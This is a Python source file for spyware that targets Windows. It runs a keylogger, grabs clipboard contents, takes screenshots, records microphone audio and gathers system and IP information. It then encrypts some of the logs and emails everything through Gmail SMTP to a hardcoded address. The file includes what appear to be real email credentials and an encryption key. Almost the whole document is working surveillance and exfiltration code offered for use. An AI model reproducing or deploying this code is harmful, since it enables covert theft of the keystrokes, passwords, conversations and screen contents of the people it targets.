from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import smtplib
import email
import imaplib

import socket
import platform

import win32clipboard

from pynput.keyboard import Key, Listener

import time
import os

from scipy.io.wavfile import write

import sounddevice as sd

from cryptography.fernet import Fernet

import getpass
import requests 
import threading

from multiprocessing import Process, freeze_support
from PIL import ImageGrab

keys_information = "key_log.txt"
system_information = "syseminfo.txt"
clipboard_information = "clipinfo.txt"
audio_information = "audio.wav"
screen_information = "screenshot.png"

keys_information_e = "e_key_log.txt"
system_information_e = "e_syseminfo.txt"
clipboard_information_e = "e_clipinfo.txt"


microphone_time = 20
time_iteration = 40
number_of_iteration_end = 10


email_address = "krushilrafaliya69@gmail.com"
password = "mkox kqin ylfh fotx"

username = getpass.getuser()


toaddr = "krushilrafaliya69@gmail.com"

key = "M83S2xydITzpx0ff6ICTPAx1jZ_njGNn8et8e1mktvA="

file_path = "D:\\project"
extend = "\\"
file_merge = file_path + extend

#mail
def send_email(filename, attachment, toaddr):
    eaddr = email_address
    
    msg = MIMEMultipart()
    
    msg['From'] = eaddr
    msg['To'] = toaddr
    msg['Subject'] = "Log File"
    
    body = "body_of_mail"
    
    msg.attach(MIMEText(body, 'plain'))
    
    filename = filename
    attachment = open(attachment, 'rb')
    
    p = MIMEBase('application', 'octet-stream')
    p.set_payload((attachment).read())
    
    encoders.encode_base64(p)
    
    p.add_header('Content-Disposition', "attachment; filename= %s" % filename)
    
    msg.attach(p)
    
    s = smtplib.SMTP('smtp.gmail.com',587)
    
    s.starttls()
    s.login(eaddr, password)
    
    text = msg.as_string()
    
    s.sendmail(eaddr, toaddr, text)
    s.quit()
    

#sys info
def computer_information():
    with open(file_path + extend  + system_information,"a") as f:
        hostname = socket.gethostname()
        IPAddr = socket.gethostbyname(hostname)
        try:
            public_ip = get("https://api.ipify.org").text
            f.write("Public IP Address:" + public_ip)
        except Exception:
            f.write("Coulden't get public ip address(most likely max use)" + "\n")
            
        f.write("Processor: " + (platform.processor()) + '\n')
        f.write("system: " + platform.system() + " " + platform.version() + '\n')
        f.write("Machine: " + platform.machine() + '\n')
        f.write("Hostname: " + hostname + '\n')
        f.write("Private IP add: " + IPAddr + "\n")
''''
computer_information()
send_email(system_information,file_path + extend + system_information, toaddr)
'''

#clip info
def copy_clipboard():
    with open(file_path + extend + clipboard_information, "a") as f:
        try:
            win32clipboard.OpenClipboard()
            pasted_data = win32clipboard.GetClipboardData()
            win32clipboard.CloseClipboard()
            f.write("Clipboard Data: \n" + pasted_data)
            
        except:
            f.write("couldn't get the clipboard info")

#record
def microphone():
    fq = 44100
    seconds = microphone_time
    
    recorder = sd.rec(int(seconds * fq),samplerate=fq, channels=2)
    sd.wait()
    
    write(file_path + extend + audio_information, fq, recorder)

#screenshot
def screenshot():
    i = ImageGrab.grab()
    i.save(file_path + extend + screen_information)
    



number_of_iteration = 0
currentTime = time.time()
stopping_Time = time.time() + time_iteration

#timer for keylogger
while number_of_iteration < number_of_iteration_end:

    count = 0
    keys = []

    def on_press(key):
        global keys, count,currentTime
        
        print(key)
        keys.append(key)
        count += 1
        currentTime = time.time()
        
        if count >= 1:
            count = 0
            write_file(keys)
            keys =[]
        
    def write_file(keys):
        with open(file_path + extend + keys_information,"a") as f:
            for key in keys:
                k = str(key).replace("'","")
                if k.find("space") > 0:
                    f.write(' ')
                    f.close()
                    
                elif k.find("enter") > 0:
                    f.write('\n')
                    f.close()
                    
                elif k.find("Key") == -1:
                    f.write(k)
                    f.close()

    def on_release(key):
        if key == Key.esc:
            return False
        if currentTime > stopping_Time:
            return False


    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
    
    if currentTime > stopping_Time:
    
        with open(file_path + extend + keys_information, "w") as f:
            f.write(" ")
    
    #send_email(keys_information,file_path + extend + keys_information, toaddr)
    
    screenshot()
    send_email(screen_information,file_path + extend + screen_information, toaddr)
    
    #copy_clipboard()
    #send_email(clipboard_information,file_path + extend + clipboard_information, toaddr)
    
    microphone()
    send_email(audio_information,file_path + extend + audio_information, toaddr)
    
    number_of_iteration += 1
    
    currentTime = time.time()
    stopping_Time = time.time() + time_iteration
    

    file_to_encrypt = [file_merge + system_information,file_merge + clipboard_information,file_merge + keys_information]
    encrypted_file_name = [file_merge + system_information_e, file_merge + clipboard_information_e, file_merge + keys_information_e]

    count = 0

    for encrypting_file in file_to_encrypt:
        
        with open(file_to_encrypt[count], 'rb') as f:
            data = f.read()
        
        fernet = Fernet(key)
        encrypted = fernet.encrypt(data)
        
        with open(encrypted_file_name[count], 'wb') as f:
            f.write(encrypted)
            
        send_email(encrypted_file_name[count], encrypted_file_name[count], toaddr)
        
        count += 1
        
#time.sleep(60)



